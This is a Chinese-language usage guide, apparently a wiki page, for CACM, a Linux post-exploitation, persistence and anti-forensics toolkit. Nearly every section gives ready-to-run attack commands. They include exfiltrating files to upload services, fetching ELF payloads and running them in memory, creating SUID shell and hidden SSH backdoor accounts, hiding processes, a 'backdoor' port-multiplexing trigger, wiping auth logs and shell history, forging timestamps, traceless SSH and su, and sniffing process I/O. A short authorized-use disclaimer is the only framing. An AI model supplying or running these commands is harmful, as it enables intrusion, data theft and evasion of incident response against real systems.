# CACM 工具使用教程

> 基于当前代码 `commands/` 目录的真实命令实现整理。
> 项目地址: https://github.com/RuoJi6/CACM

---

## 📖 简介

**CACM (Come and catch me)** 是一款 Go 编写的 Linux **后渗透 / 权限维持 / 反取证** 工具集。当前版本（`v1.0`）共集成 **37** 个命令模块，涵盖：

- 信息收集（端口扫描、子域名、密钥/凭证扫描、EDR 识别、Java/Docker 信息）
- 网络隐蔽（Ghost IP、端口复用、TCP 转发、隐蔽下载/上传）
- 远程访问与传输（静默 SSH/SCP）
- 权限提升与维持（SUID Shell、SSH 后门用户、用户切换）
- 隐蔽 & 反取证（进程隐藏、隐藏 HOME / tmux、时间戳修纂、日志清理、安全删除）
- 数据采集（进程 I/O 嗅探、SSH 流量监控）
- 代码执行（内存执行）

工具特点：

- 单文件二进制（Go 静态编译），适合上传到目标主机离线运行
- 内置中英文双语（构建标签切换），ATT&CK 战术映射明确
- 支持交互式 Shell 与单命令两种使用模式
- 资源（指纹库、配置）压缩内嵌，UPX 压缩兼容

---

## 🚀 快速开始

### 启动方式

```bash
# 1. 交互式模式（推荐）
./CACM
# 输入 xhelp 查看所有可用命令
CACM> xhelp

# 2. 单命令执行
./CACM -c "scan 192.168.1.0/24 -p 22,80,443"

# 3. 显示总帮助
./CACM -h
```

### 命令通用约定

- 所有命令支持 `--help` / `-h` 查看自身参数
- 大量命令支持 `-o <file>` 输出结果到文件
- 涉及网络下载的命令通常支持 `--unsafe` 跳过 SSL 验证

---

## 🛠️ 命令分类详解

按照 ATT&CK 战术与实际用途分组，每个命令包含：功能 · 主要参数 · 典型用法。

---

### 一、信息收集 / Reconnaissance

#### 🔹 `scan` — 端口扫描与服务指纹（T1046）

基于 gogo 的高性能扫描，支持自动线程优化、服务/中间件指纹识别。

```bash
scan 192.168.1.0/24 -p 22,80,443      # 子网扫描指定端口
scan example.com -p 1-65535 -t 4000   # 全端口高并发扫描
scan 10.0.0.1 --timeout 5000          # 调高连接超时
```

#### 🔹 `netspy` — 主机存活与 ARP 扫描（T1018）

```bash
netspy ping 192.168.1.1
netspy arp  192.168.1.0/24
netspy scan 10.0.0.0/24
```

#### 🔹 `dns` — 并发 DNS 解析（T1590.005）

```bash
dns google.com github.com baidu.com
```

#### 🔹 `rdns` — 多源反向 DNS（T1590.005）

```bash
rdns 8.8.8.8 1.1.1.1 4.4.4.4
```

#### 🔹 `sub` — 公开数据库子域枚举（T1590.005）

通过 crt.sh、ip.thc.org 等公开来源批量枚举子域。

```bash
sub example.com
```

#### 🔹 `find_subdomains` — 文件中提取子域（T1083）

```bash
find_subdomains target.com                # 当前目录
find_subdomains target.com /var/log /tmp  # 指定多目录
```

#### 🔹 `ws` — 服务器/主机信息收集（T1082）

```bash
ws https://example.com
ws 192.168.1.1:8080
```

#### 🔹 `xpty` — 已登录用户/终端发现（T1033）

```bash
xpty
```

#### 🔹 `wfind` — 可写目录发现（T1083）

```bash
wfind /var/www
wfind /tmp /var/tmp /home
```

#### 🔹 `np` — 中文友好的密钥扫描（T1552.001）

支持密码、API Key、Token 等正则匹配，输出可读性高。

```bash
np /tmp
np /home/user --force
np /var/www -o secrets.txt
```

#### 🔹 `searchall` — 全局秘密扫描（T1552.001）

可扫描文件系统及环境变量，支持自定义正则。

```bash
searchall /home
searchall / --workers 8 --env
searchall /var/www --custom-regex "password.*=.*" -o leak.txt
```

#### 🔹 `lpe` — 内存运行 linPEAS / winPEAS（T1068）

```bash
lpe                                # 默认在内存中执行
lpe --download-only                # 仅下载
lpe -u https://custom/linpeas.sh --unsafe --timeout=30
```

#### 🔹 `edr` — EDR/AV/防火墙识别（T1518.001）

```bash
edr scan
edr scan -v
edr check -o edr_result.txt
```

#### 🔹 `jarspy` — Java 进程 / JAR 分析（T1592.002）

```bash
jarspy --list                      # 仅列出 Java 进程
jarspy --list -o /tmp/jars         # 列出并提取 JAR
jarspy --jps                       # 类 jps 模式
jarspy --heapdump heap.hprof       # 导出堆转储
jarspy --decompile                 # 反编译 JAR
```

#### 🔹 `xdocker` — Docker 容器发现/提取（T1613）

```bash
xdocker list
xdocker images
xdocker search password
xdocker extract <container_id> /etc/passwd
```

---

### 二、网络隐蔽 / Network Stealth

#### 🔹 `xghostip` — Ghost IP 虚拟 IP（T1090.003）

通过 `iptables` + 虚拟接口构造源 IP 伪装，需 root。

```bash
GHOST_IP=192.168.1.100 xghostip start
xghostip stop
```

| 环境变量 | 说明 |
|---|---|
| `GHOST_IP` / `GHOST_IP_WAN` / `GHOST_IP_LAN` | 伪装 IP |
| `GHOST_NAME` | 进程名伪装 |
| `GHOST_IPT` | iptables 二进制路径 |

#### 🔹 `xbounce` — TCP 转发/代理（T1090.001）

```bash
xbounce 8888 192.168.1.100 22   # 本地 8888 → 远程 22
xbounce list
xbounce stop 8888
```

#### 🔹 `portmux` — 端口复用（T1090.001）

在合法端口（如 80）上设置触发器，匹配特定流量后转发到隐蔽后端。

```bash
portmux setup 80 192.168.1.100 4444 "USER-AGENT: backdoor"
portmux activate 80 "trigger_pattern"
portmux status
portmux cleanup
```

#### 🔹 `dl` — 多方式下载（T1071.001）

```bash
dl https://example.com/f.zip
dl https://raw.githubusercontent.com/... -g           # 走 GitHub 代理
dl https://example.com/x.sh --unsafe -o x.sh
dl https://example.com/f --method=python
```

#### 🔹 `transfer` — 文件上传外泄（T1041）

```bash
transfer /tmp/data.tar.gz
transfer /var/www --name exfil.tar
transfer /tmp/secret.txt --provider bashupload --unsafe
```

---

### 三、远程访问 / Remote Access

#### 🔹 `xssh` — 静默 SSH（T1021.004）

跳过 `known_hosts` 校验、复用 ControlMaster、避免在远端留下登录痕迹。

```bash
xssh user@example.com
xssh root@10.0.0.1 'whoami; id'
xssh -p 2222 admin@target.com
```

#### 🔹 `xscp` — 静默 SCP（T1021.004）

```bash
xscp /tmp/file user@10.0.0.1:/tmp/
xscp user@remote:/etc/passwd /tmp/passwd
```

---

### 四、权限提升 / Privilege Escalation

#### 🔹 `xsu` — 静默用户切换（T1134.001，需 root）

无 `wtmp`/`utmp`/`lastlog` 痕迹，避免传统审计。

```bash
xsu root
xsu mysql /bin/bash
xsu nobody whoami
```

#### 🔹 `suidshell` — SUID Shell 后门（T1548.001，需 root）

```bash
suidshell create                                        # 创建默认 SUID Shell
suidshell create --path=/tmp/.sx --immutable            # 不可删除
suidshell create --path=/tmp/.sx --reference=/bin/ls --no-time  # 借用时间戳
suidshell delete --path=/tmp/.sx
```

#### 🔹 `lpe` — 自动化提权检测

参见上文「信息收集」章节。

---

### 五、权限维持 / Persistence

#### 🔹 `ssh_backdoor` — SSH 后门用户（T1136.001，需 root）

```bash
ssh_backdoor add backup pass123                    # 添加用户
ssh_backdoor key backup "ssh-rsa AAAAB3NzaC..."    # 写入公钥
ssh_backdoor hide backup                           # 隐藏账户
ssh_backdoor protect                               # 防修改保护
ssh_backdoor list
ssh_backdoor remove backup
ssh_backdoor service start                         # 管理 sshd
```

---

### 六、隐蔽 & 反取证 / Stealth & Anti-Forensics

#### 🔹 `hide` — 进程隐藏（T1055，需 root）

通过 `bind mount` 覆盖 `/proc/<pid>` 实现 ps/top 不可见。

```bash
hide 12345
hide list                # 当前隐藏列表
hide unhide 12345
hide unhide 11,22,33     # 批量恢复
hide unhide-all
hide cleanup
```

#### 🔹 `xhome` — 隐藏 HOME（T1564.001）

为攻击者创建独立的隐藏 HOME 工作目录，避免污染目标用户家目录。

```bash
xhome create
xhome create --path=/tmp/.workspace
xhome status
xhome cd
xhome destroy
```

#### 🔹 `xtmux` — 隐藏 tmux 会话（T1564.001）

```bash
xtmux new-session -d -s hidden
xtmux attach -t hidden
xtmux list-sessions
```

#### 🔹 `ctime` — 同步 ctime 到 mtime（T1070.006，需 root）

```bash
ctime /tmp/a.txt
ctime /tmp/a.txt /tmp/b.txt
```

#### 🔹 `notime` — 借用时间戳执行命令（T1070.006，需 root）

以参考文件的时间戳为「当前时间」执行命令。

```bash
notime /etc/passwd touch /tmp/newfile
notime /usr/bin/bash cp /tmp/x /usr/bin/
```

#### 🔹 `notime_cp` — 时间戳保留复制（T1070.006）

```bash
notime_cp /etc/passwd /tmp/passwd.bak
notime_cp /original/dir /new/dir
```

#### 🔹 `shred` — 安全删除（T1070.004）

```bash
shred /tmp/x.log
shred /tmp/a /tmp/b /tmp/c
```

#### 🔹 `xlog` — 日志行删除 / journal 清理（T1070.003，需 root）

```bash
xlog "admin login"  /var/log/auth.log
xlog "curl"         /home/user/.bash_history
xlog --journal --since="2024-01-01"
```

#### 🔹 `historydel` — Shell 历史清理（T1070.003）

```bash
historydel list                  # 列出
historydel search "curl" root    # 搜索某用户的历史
historydel delrange 10 20        # 删除指定行范围
historydel clear                 # 清空所有历史
```

---

### 七、代码执行 / Execution

#### 🔹 `memexec` — 内存执行（T1055）

无落盘运行，可从 URL/stdin 读取并直接在内存执行。

```bash
memexec /tmp/payload arg1 arg2
memexec https://example.com/elf
curl -s https://example.com/elf | memexec
```

---

### 八、数据采集 & 监控 / Data Collection

#### 🔹 `tit` — 进程 I/O 嗅探（T1056.001，需 root）

```bash
tit list                  # 列出可监听的目标进程
tit 12345 30              # 监听 PID 12345，30 秒
tit 12345 60 --debug
```

#### 🔹 `sshmon` — SSH 监控（T1040）

监听 SSH 会话/网络流量，可加密、隐蔽、限大小。

```bash
sshmon start
sshmon start --size=100 --encrypt --stealth
sshmon logs --tail=50
sshmon status
sshmon stop
sshmon clean
```

---

## 🔧 环境变量 / Environment Variables

```bash
# 加密密钥（部分内部加解密功能使用）
export HS_TOKEN="your_secret_key_here"

# CACM 工作目录
export CACM_HOME="/tmp/.cacm_workspace"

# Ghost IP
export GHOST_IP=192.168.1.100
export GHOST_NAME=kworker/u2:1
```

---

## 🔐 权限要求摘要

| 类别 | 命令 |
|---|---|
| 必须 root | `ctime` `notime` `xghostip` `hide` `xlog` `portmux` `xbounce` `ssh_backdoor` `suidshell` `tit` `xsu` |
| Docker 组或 root | `xdocker` |
| 普通用户即可 | 其余命令 |

---

## ⚠️ 合法使用声明

- 仅限**授权**渗透测试与安全研究
- 使用前必须取得目标系统**书面授权**
- 严格遵守当地法律法规，不得用于任何非法活动
- 工具作者与维护者**不对滥用承担任何责任**

---

## 🔗 相关链接

- 项目主页: https://github.com/RuoJi6/CACM
- 速查表: [CACM 工具速查表](./CACM-工具速查表---CACM-Tools-Reference-Table)
- English: [CACM Tool Usage Guide](./CACM-Tool-Usage-Guide)

---
*CACM (Come and catch me) – Linux 后渗透 / 权限维持 / 反取证工具集 v1.0*
